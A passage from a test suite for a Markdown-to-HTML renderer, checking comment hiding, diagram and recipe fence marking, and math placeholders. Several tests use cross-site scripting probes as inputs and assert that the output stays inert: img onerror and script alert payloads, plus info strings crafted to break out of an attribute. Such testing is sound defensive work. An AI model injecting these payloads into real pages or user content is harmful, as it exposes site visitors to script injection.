    expect(renderMarkdownToHtml("<!-- a --> mid <!-- b -->")).toBe("<p>mid</p>");
  });

  it("keeps an unclosed comment visible instead of hiding the rest of the document", () => {
    const html = renderMarkdownToHtml("<!-- unclosed\n\n## Next section\n\nmore");
    expect(html).toContain("&lt;!-- unclosed");
    expect(html).toContain("Next section");
    expect(html).toContain("more");
  });

  it("leaves a comment inside a code span or a code block alone: that is code", () => {
    expect(renderMarkdownToHtml("`<!-- code -->`")).toBe("<p><code>&lt;!-- code --&gt;</code></p>");
    expect(renderMarkdownToHtml("```\n<!-- fenced -->\n```")).toContain("&lt;!-- fenced --&gt;");
    expect(renderMarkdownToHtml("    <!-- indented code -->")).toContain("&lt;!-- indented code --&gt;");
  });

  it("drops a comment inside a raw HTML block, which still shows as escaped source", () => {
    const html = renderMarkdownToHtml("<div>\n<!-- note -->\n</div>");
    expect(html).not.toContain("note");
    expect(html).toContain("&lt;div&gt;");
  });

  // Hiding only ever removes output. Nothing a comment holds, and nothing
  // around it shaped to close it early, becomes markup.
  it("never turns markup inside or around a comment into a live element", () => {
    for (const source of [
      "<!-- <img src=x onerror=alert(1)> -->",
      "x <!-- --> <img src=x onerror=alert(1)> -->",
      "<!-- --> <img src=x onerror=alert(1)>",
      "<!-- unclosed <script>alert(1)</script>",
      "<div><!<!-- x -->-- <img src=x onerror=alert(1)> --></div>",
    ]) {
      const html = renderMarkdownToHtml(source);
      expect(html).not.toMatch(/<(img|script|div)/i);
    }
  });

  it("gives a comment line's visible tail its source line", () => {
    expect(renderMarkdownToHtml("Intro\n\n<!-- note --> tail", { lineAttribute: true })).toBe(
      '<p data-md-line="1" data-md-line-end="1">Intro</p>\n\n<p data-md-line="3" data-md-line-end="3">tail</p>',
    );
  });

  it("hides a comment in placeholder mode too, beside a real marker", () => {
    const html = renderMarkdownToHtml("a <!-- note --> <!--mica:c:abcdef1234-->b<!--/mica:c:abcdef1234-->", { markers: "placeholder" });
    expect(html).not.toContain("note");
    expect(html).toContain("mica-anchor");
    expect(renderMarkdownToHtml("a <!-- note --> <!--mica:c:abcdef1234-->b<!--/mica:c:abcdef1234-->")).toBe("<p>a  b</p>");
  });
});

describe("the diagrams option", () => {
  const FENCE = "```mermaid\nflowchart LR\n  A --> B\n```";

  it("marks a diagram fence with a fixed data-diagram value, its source still escaped text", () => {
    expect(renderMarkdownToHtml(FENCE, { diagrams: true })).toBe('<pre data-diagram="mermaid"><code>flowchart LR\n  A --&gt; B</code></pre>');
    expect(renderMarkdownToHtml('```Mermaid title="x"\ngraph TD\n```', { diagrams: true })).toContain('data-diagram="mermaid"');
  });

  it("marks a chart and a wireframe the same way", () => {
    expect(renderMarkdownToHtml('```vega-lite\n{"mark": "bar"}\n```', { diagrams: true })).toBe(
      '<pre data-diagram="vega-lite"><code>{&quot;mark&quot;: &quot;bar&quot;}</code></pre>',
    );
    expect(renderMarkdownToHtml("```vegalite\n{}\n```", { diagrams: true })).toContain('data-diagram="vega-lite"');
    expect(renderMarkdownToHtml("```wirelith\nscreen\n```", { diagrams: true })).toBe('<pre data-diagram="wirelith"><code>screen</code></pre>');
    expect(renderMarkdownToHtml("```vega\n{}\n```", { diagrams: true })).not.toContain("data-diagram");
  });

  it("is off unless asked for", () => {
    expect(renderMarkdownToHtml(FENCE)).toBe("<pre><code>flowchart LR\n  A --&gt; B</code></pre>");
  });

  it("marks only the languages a host lists", () => {
    const doc = `${FENCE}\n\n\`\`\`wirelith\nscreen\n\`\`\`\n`;
    const result = renderMarkdown(doc, { diagrams: ["mermaid"] });
    expect(result.html).toContain('data-diagram="mermaid"');
    expect(result.html).not.toContain('data-diagram="wirelith"');
    expect(result.diagrams).toEqual(["mermaid"]);
    expect(renderMarkdown(doc, { diagrams: true }).diagrams).toEqual(["mermaid", "wirelith"]);
    // @ts-expect-error a name outside the closed set marks nothing
    expect(renderMarkdownToHtml("```js\nx\n```", { diagrams: ["js"] })).toBe("<pre><code>x</code></pre>");
  });

  it("marks only known languages, and never echoes the info string", () => {
    for (const info of ["js", "mermaidx", 'mermaid"><script>', '" onload="x', ""]) {
      const html = renderMarkdownToHtml(`\`\`\`${info}\nx\n\`\`\``, { diagrams: true });
      expect(html).not.toContain("data-diagram");
      expect(html).not.toContain("<script");
    }
    expect(renderMarkdownToHtml("    indented code", { diagrams: true })).not.toContain("data-diagram");
  });

  it("keeps the source lines beside the marker", () => {
    expect(renderMarkdownToHtml(`Intro\n\n${FENCE}`, { diagrams: true, lineAttribute: true })).toContain(
      '<pre data-md-line="3" data-md-line-end="6" data-diagram="mermaid">',
    );
  });
});

describe("the recipes and math options", () => {
  const RECIPE = "```mica-recipe\nevery: mon\nby: 08:45\n---\nUpdate the <b>table</b>.\n```";

  it("marks a recipe fence with a fixed data-recipe, its source still escaped text", () => {
    expect(renderMarkdownToHtml(RECIPE)).not.toContain("data-recipe");
    expect(renderMarkdownToHtml(RECIPE, { recipes: true })).toBe(
      '<pre data-recipe="1"><code>every: mon\nby: 08:45\n---\nUpdate the &lt;b&gt;table&lt;/b&gt;.</code></pre>',
    );
    expect(renderMarkdownToHtml(RECIPE, { recipes: "plain" })).toContain('<pre data-recipe="plain">');
    expect(renderMarkdown(RECIPE, { recipes: true }).recipes).toBe(1);
  });

  it("marks only a fence whose info string is exactly the recipe's", () => {
    for (const info of ["mica-recipe x", "Mica-Recipe", "mica-recipes", 'mica-recipe"><script>']) {
      expect(renderMarkdownToHtml(`\`\`\`${info}\nx\n\`\`\``, { recipes: true })).not.toContain("data-recipe");
    }
    expect(renderMarkdownToHtml("~~~ mica-recipe \nx\n~~~", { recipes: true })).toContain('data-recipe="1"');
  });

  it("marks math as placeholders holding the source as escaped text", () => {
    const doc = "Inline $a<b$ here.\n\n$$\nx < y\n$$\n\n```math\n\\frac{1}{2}\n```\n";
    const result = renderMarkdown(doc, { math: true, lineAttribute: true });
    expect(result.math).toBe(3);
    expect(result.html).toContain('<span class="md-math" data-math="inline">$a&lt;b$</span>');
    expect(result.html).toContain('<div class="md-math md-math-block" data-math="display" data-md-line="3" data-md-line-end="5">$$\nx &lt; y\n$$</div>');
    expect(result.html).toContain('<div class="md-math md-math-block" data-math="fence" data-md-line="7" data-md-line-end="9">\\frac{1}{2}</div>');
  });

  it("shows math as its source without the option, never as Markdown", () => {
    expect(renderMarkdownToHtml("An $a_1 * b_2 * c$ sum.")).toBe("<p>An $a_1 * b_2 * c$ sum.</p>");
    expect(renderMarkdownToHtml("$$\nx_1\n$$")).toBe("<p>$$\nx_1\n$$</p>");
    expect(renderMarkdownToHtml("```math\nx\n```")).toBe("<pre><code>x</code></pre>");
    expect(renderMarkdown("$x$").math).toBe(0);
  });

  it("leaves prices alone", () => {
    expect(renderMarkdownToHtml("It costs $5 or $10, not $20,000.", { math: true })).toBe("<p>It costs $5 or $10, not $20,000.</p>");
  });
});
